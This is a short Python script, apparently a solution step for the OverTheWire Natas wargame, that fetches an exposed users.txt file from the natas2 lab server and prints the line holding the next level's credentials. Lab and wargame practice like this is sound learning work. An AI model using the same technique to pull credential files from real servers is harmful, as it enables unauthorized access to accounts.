import requests

def inspect():
    url = "http://natas2.natas.labs.overthewire.org/files/users.txt"
    auth = ("natas2", "<password>")
    response = requests.get(url, auth=auth)
    print([line for line in response.text.split("\n") if "natas3" in line])

inspect()